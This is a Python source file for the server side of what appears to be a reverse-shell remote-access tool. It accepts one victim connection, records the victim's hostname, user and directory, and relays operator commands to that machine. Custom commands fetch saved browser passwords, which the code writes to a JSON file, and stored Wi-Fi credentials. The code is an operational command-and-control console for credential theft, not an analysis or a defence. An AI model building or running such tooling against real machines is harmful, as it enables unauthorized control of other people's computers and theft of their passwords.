"Server Side Script"
from .TCPParent import *
from .Constants import *
from colorama import Fore, init
from typing import Literal
import socket
import json
import sys
import os
import readline

readline.set_completer(autoComplete)
readline.parse_and_bind("tab: complete")

init(autoreset=True)

__all__ = ["TCPServer"]


class TCPServer(TCPParent):
    def __init__(self, IP: str, PORT: int | str) -> None:
        super().__init__(IP, PORT)
        self.__IP: str = IP
        self.__PORT: int = int(PORT)
        self.__socket: socket.socket = self.__getVars("__socket")
        self.__currentDir: str = "~"
        self.__hostname: str = ""
        self.__username: str = ""

    def listen(self) -> None:
        try:
            self.__socket.bind((self.__IP, self.__PORT))
            sys.stdout.write(
                generalPrint(
                    "*",
                    "Connection Successful",
                    f"""    {self.__IP}:{self.__PORT}\n    http://{self.__IP}:{self.__PORT}""",
                )
            )

            self.__socket.listen(1)
            client, address = self.__socket.accept()

            response = client.recv(1024).decode()
            if response and response.strip().startswith("x-t"):
                obj = json.loads(response.removeprefix("x-t"))
                self.__currentDir = obj.get("pwd", "~")
                self.__hostname = obj.get("hostname", "hostname-null")
                self.__username = obj.get("username", "username-null")

            sys.stdout.write(
                generalPrint(
                    "+", "Connection Accepted", f"""    -> {address[0]}:{address[1]}"""
                )
            )
            self.__handleCommand(client, address)
        except ConnectionRefusedError:
            self.__printErrorAndExit(
                f"Cannot connect to the Host '{self.__IP}:{self.__PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Aborted",
                "ConnectionAbortedError",
            )
        except ConnectionResetError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Reset",
                "ConnectionResetError",
            )
        except ConnectionError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'",
                "ConnectionError",
            )
        except Exception as e:
            self.__printErrorAndExit(f"{e}", "Unhandled Error")

    def __handleCommand(self, client: socket.socket, address: tuple[str, int]) -> None:
        self.terminalClean("clear")
        self.styled_print(
            "Execute your Payload Commands (type 'Help' to see available commands).",
            message_type="internal",
        )
        print()
        try:
            while True:
                input_string = self.getTerminalString(
                    self.__username, self.__hostname, self.__currentDir
                )
                command = input(input_string)
                if len(command) > 0:
                    status: bool = False
                    if (
                        command in INTERNAL_COMMANDS
                        or command.split(" ")[0] in INTERNAL_COMMANDS
                    ):
                        status = self.__handleInternalCommands(command, address)
                    elif (
                        command in EXTERNAL_COMMANDS
                        or command.split(" ")[0] in EXTERNAL_COMMANDS
                    ):
                        status = self.__handleExternalCommands(client, command)
                    elif (
                        command in CUSTOM_COMMANDS
                        or command.split(" ")[0] in CUSTOM_COMMANDS
                    ):
                        status = self.__handleCustomCommands(client, command)
                    elif command in GENERAL_COMMANDS:
                        status = self.__handleGeneralCommands(client, command)
                    else:
                        status = self.__handleOtherCommands(client, command)
                    if not status:
                        sys.stdout.write("\n")
                else:
                    sys.stdout.write(
                        f"{Fore.CYAN}Empty command doesn't make sense.\n\n"
                    )

        except KeyboardInterrupt:
            self.close(client)
            print()
            print(self.endingStatement)
            sys.exit(0)

    def __handleInternalCommands(
        self, command: str, address: tuple[str, int]
    ) -> Literal[True] | None:
        """Internal Commands
        Handle command that are specifically for the server-side scripts.
        Without concerning client, it handles commands.

        It doesn't send command to the client.

        Args:
            command (str): Command to execute
            address (tuple[str, int]): Address IP: str and PORT: int of the connected client.

        Returns:
            Literal[True] | None: Representing extraspaces to print.
        """
        lower_command = command.lower()
        if lower_command == "help":
            print(f"{Fore.CYAN}Help is not implemented yet!!")  # ! For now
        elif lower_command in ["cls", "clear", "clean"]:
            self.terminalClean(lower_command)
            return True
        elif lower_command.split(" ")[0] == "target":
            try:
                cmd = lower_command.split(" ")[1]
                if cmd.strip() == "endpoint":
                    print()
                    sys.stdout.write(
                        f"{Fore.CYAN}Target is Listening from \n{Fore.LIGHTCYAN_EX}    IP   -> {address[0]}\n    PORT -> {address[1]}\n"
                    )
            except ValueError:
                pass
        elif lower_command.split(" ")[0] == "echo":
            full_content = command.removeprefix("echo").lstrip()

            if ">>" in full_content:
                content, output = full_content.split(">>")
                if output.strip() != "":
                    file = open(output, "a")
                    file.write(content.rstrip())
                    file.close()
            elif ">" in full_content:
                content, output = full_content.split(">")
                if output.strip() != "":
                    file = open(output, "w")
                    file.write(content.rstrip())
                    file.close()
            else:
                if full_content != "":
                    print(f"{full_content}")
        else:
            print("Command is not available for now.")

    def __handleExternalCommands(
        self, client: socket.socket, command: str
    ) -> Literal[True] | None:
        """External Commands
        It sends command to the client and manipulate the response from the client instead of simply printing to the stdout.

        Args:
            client (socket.socket): Socket of concerning client.
            command (str): Command to be executed.

        Returns:
            Literal[True] | None: Representing wheather to print extraspace or not
        """
        if command.lower() in ["pwd", "cd"]:
            self.send(client, "pwd")
            msg = self.isSuccess(self.read(client))
            if msg:
                sys.stdout.write(f"{Fore.LIGHTCYAN_EX}{msg}\n")
        elif command.lower().startswith("cd"):
            self.send(client, command)
            msg = self.isSuccess(self.read(client))
            if msg:
                self.__currentDir = msg
        return

    def __handleCustomCommands(
        self, client: socket.socket, command: str
    ) -> Literal[True] | None:
        """Custom Commands
        Commands defined by myself.

        Args:
            client (socket.socket): Socket of concerning client
            command (str): Command to execute

        Returns:
            Literal[True] | None: Represent wheather to print extraspace or not.
        """

        self.send(client, command)
        response = self.isSuccess(self.read(client))
        if command == "Browser-Password":
            if response:
                input_text = input("\033[1;36mFilename >> ")

                filename, ext = os.path.splitext(input_text.strip())
                fullname = filename + (ext if ext != "" else ".json")
                if os.path.exists(fullname):
                    sys.stdout.write(
                        f"{Fore.RED}Given file already exists. Do you want to overide?\n"
                    )
                    yn = input(f"\033[1;31mY/n").lower()
                    if yn in ["n", "no"]:
                        return
                with open(fullname, "w") as file:
                    json.dump(json.loads(response), file, indent=4)
                sys.stdout.write(f"{Fore.CYAN}Password(s) are written to {fullname}\n")
            return
        elif command == "List-WiFi":
            if response:
                sys.stdout.write(response + "\n")
            return
        elif command.startswith("Get-WiFi"):
            if response:
                sys.stdout.write(response)
            return

    def __handleGeneralCommands(
        self, client: socket.socket, command: str
    ) -> Literal[True] | None:
        """General Commands
        This is same as Internal Command but this will be sent to the client

        Args:
            client (socket.socket): Socket to the concerning client
            command (str): Command to send over

        Returns:
            Literal[True] | None: Indicating wheather to print extralines
        """
        self.send(client, command)
        if command.lower() == "exit":
            self.close(client)
            print(self.endingStatement)
            sys.exit(0)
        return None

    def __handleOtherCommands(
        self, client: socket.socket, command: str
    ) -> Literal[False] | None:
        """Handle Commands that are not specific to any catergories

        Args:
            client (socket.socket): Socket of the concerning client
            command (str): Command to execurte

        Returns:
            Literal[False] | None: Indicate wheather to print extra-line or not.
        """
        self.send(client, command)
        response = self.read(client)

        if response.strip() != "":
            if response.startswith(MOD_IDENTIFIER["error"]):
                sys.stderr.write(response.removeprefix(MOD_IDENTIFIER["error"]))
            elif response.startswith(MOD_IDENTIFIER["success"]):
                sys.stderr.write(response.removeprefix(MOD_IDENTIFIER["success"]))
        else:
            self.styled_print(
                "Command returned None", "Execution Successful:", "okay", 1
            )

    def isSuccess(self, response: str) -> str | None:
        if response.startswith(MOD_IDENTIFIER["error"]):
            sys.stderr.write(f"{response.removeprefix(MOD_IDENTIFIER['error'])}")
        elif response.startswith(MOD_IDENTIFIER["success"]):
            response = response.removeprefix(MOD_IDENTIFIER["success"])
            return response

    def close(self, client: socket.socket) -> None:
        try:
            client.close()
            self.__socket.close()
        except OSError:
            ...

    def __getVars(self, var_name: str, parentID: str = "_TCPParent") -> str:
        return getattr(self, f"{parentID}{var_name}")

    def __printErrorAndExit(self, message: str, heading: str | None = None) -> None:
        self.styled_print(message, heading, "error")
        self.__socket.close()
        sys.exit(1)
